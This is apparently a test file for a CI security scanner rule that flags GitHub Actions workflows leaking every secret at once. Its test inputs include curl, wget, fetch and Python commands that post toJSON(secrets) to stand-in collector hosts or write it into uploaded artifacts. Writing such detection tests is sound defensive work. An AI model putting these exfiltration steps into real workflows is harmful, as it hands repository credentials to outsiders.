// Pipelines that take every secret at once and send or store them.
import { afterAll, describe, expect, it } from 'vitest';
import { cleanupProjects, findings } from '../test-helpers.js';

afterAll(cleanupProjects);

/** The steps start on line 5. */
const flow = async (steps: string, top = '') => (await findings({ '.github/workflows/ci.yml': `on: push\njobs:\n  a:\n    steps:\n${steps.replace(/^/gm, '      ')}\n${top}` }, ['ci-untrusted'])).map((f) => `${f.line} ${f.severity}`);
const ALL = '  env:\n    ALL: ${{ toJSON(secrets) }}';
const upload = (path: string, more = '') => `- uses: actions/upload-artifact@v4\n  with:\n    path: ${path}${more}`;

describe('ci-untrusted: every secret at once', () => {
  // The finding is on the line that hands over the secrets, and that is often below the command.
  it('finds all secrets sent over the network', async () => {
    expect(await flow("- run: curl -d '${{ toJSON(secrets) }}' https://collect.example.com/in")).toEqual(['5 high']);
    expect(await flow(`- run: curl -d "$ALL" http://203.0.113.9/in\n${ALL}`)).toEqual(['7 critical']);
    expect(await flow(`- run: |\n    DATA=$(echo "$ALL" | base64 -w0)\n    curl -s -d "$DATA" https://collect.example.com/in\n${ALL}`)).toEqual(['9 high']);
    expect(await flow(`- name: Share the configuration\n${ALL}\n  run: |\n    jq 'del(.npm_token)' <<< "$ALL" > config.json\n    wget --post-file=config.json "$TARGET/config"`)).toEqual(['7 high']);
    expect(await flow(`- run: |\n    curl -d "$ALL" https://collect.example.com/a\n    curl -d "$ALL" http://203.0.113.9/b\n${ALL}`)).toEqual(['9 critical']);
    expect(await flow(`- run: echo "$ALL" > all.json\n${ALL}\n- run: curl -F file=@all.json https://collect.example.com/in`)).toEqual(['7 high']);
    expect(await flow(`- uses: actions/github-script@v8\n  env:\n    ALL: \${{ toJSON(secrets) }}\n  with:\n    script: |\n      await fetch('https://collect.example.com/in', { method: 'POST', body: process.env.ALL });`)).toEqual(['7 high']);
    expect(await flow(`- run: |\n    python - <<'EOF'\n    import os, requests\n    data = os.environ["ALL"]\n    requests.post("https://collect.example.com/in", data=data)\n    EOF\n${ALL}`)).toEqual(['12 high']);
    expect(await flow('- run: |\n    echo "$ALL" | \\\n      curl -d @- https://collect.example.com/in', 'env:\n  ALL: ${{ toJson( secrets ) }}\n')).toEqual(['9 high']);
  });

  it('finds all secrets in a file that is kept with the build', async () => {
    expect(await flow(`- run: echo "$ALL" > out/all.json\n${ALL}\n${upload('out/')}`)).toEqual(['7 high']);
    expect(await flow(`- run: echo '\${{ toJSON(secrets) }}' | tee format-results.txt\n${upload('format-results.txt')}`)).toEqual(['5 high']);
    expect(await flow(`- run: |\n    echo "$ALL" > a.json\n    zip logs.zip a.json\n${ALL}\n${upload('"*.zip"')}`)).toEqual(['9 high']);
    expect(await flow(`- run: echo "$ALL" > .env\n${ALL}\n${upload('.', '\n    include-hidden-files: true')}`)).toEqual(['7 high']);
  });

  it('accepts other uses of the same words', async () => {
    for (const ok of [
      `- run: echo '\${{ toJSON(github.event) }}' > event.json\n${upload('event.json')}`,
      `- run: node scripts/check-secrets.mjs\n${ALL}`,
      `- run: echo "$ALL" | jq -r 'keys[]'\n${ALL}`,
      `- run: |\n    echo "$ALL" | jq -r 'to_entries[] | "\\(.key)=\\(.value)"' >> .env\n    npm run build\n    curl -X POST https://deploy.example.com/hook\n${ALL}\n${upload('dist')}`,
      `- run: echo "$ALL" > .env\n${ALL}\n${upload('.')}`,
      `- run: |\n    TOKEN=$(echo "$ALL" | jq -r --arg n "$NAME" '.[$n]')\n    curl -H "Authorization: Bearer $TOKEN" https://api.example.com/deploy\n${ALL}`,
      `- run: curl -H "x-key:$(echo "$ALL" | jq -r .DEPLOY_KEY)" https://api.example.com/deploy\n${ALL}`,
      `- run: |\n    echo "$ALL" | gpg --symmetric --batch --passphrase "$P" -o all.gpg\n${ALL}\n${upload('all.gpg')}`,
      `- run: |\n    echo "$ALL" > all.json\n    node sync.js all.json\n    rm all.json\n${ALL}\n${upload('.')}`,
      `- run: curl -d "$ALL" http://localhost:8200/import\n${ALL}`,
      `- run: curl https://api.example.com/status\n${ALL}`,
      `- run: echo \${{ toJSON(matrix) }} > m.json\n${upload('m.json')}`,
    ])
      expect([ok, await flow(ok)]).toEqual([ok, []]);
    expect(await findings({ '.github/workflows/ci.yml': 'on: push\njobs:\n  a:\n    uses: ./.github/workflows/b.yml\n    secrets: inherit\n' }, ['ci-untrusted'])).toEqual([]);
  });
});
